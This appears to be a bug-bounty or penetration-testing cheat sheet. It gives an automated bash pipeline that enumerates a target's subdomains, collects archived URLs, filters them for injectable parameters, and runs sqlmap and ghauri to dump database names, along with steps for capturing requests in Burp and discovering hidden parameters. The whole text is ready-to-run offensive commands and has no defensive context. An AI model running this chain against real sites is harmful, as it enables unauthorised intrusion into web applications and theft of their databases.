# Automation Workflow

```bash
# Full pipeline
sublist3r -d target | tee domains
cat domains | httpx | tee alive
cat alive | waybackurls | tee urls
gf sqli urls >> sqli
sqlmap -m sqli --dbs --batch

# Targeted with Burp capture
# 1. Capture request → Send to Active Scanner
# 2. Review SQL findings → manually verify
# 3. Export request file → sqlmap -r req.txt --dbs

# Blind SQLi (Ghauri — faster for time-based)
ghauri -u "https://target.com/page?id=1" --dbs

# Hidden parameter discovery
hakrawler -url https://target.com | tee crawl
arjun -i crawl -oJ params.json
```

---
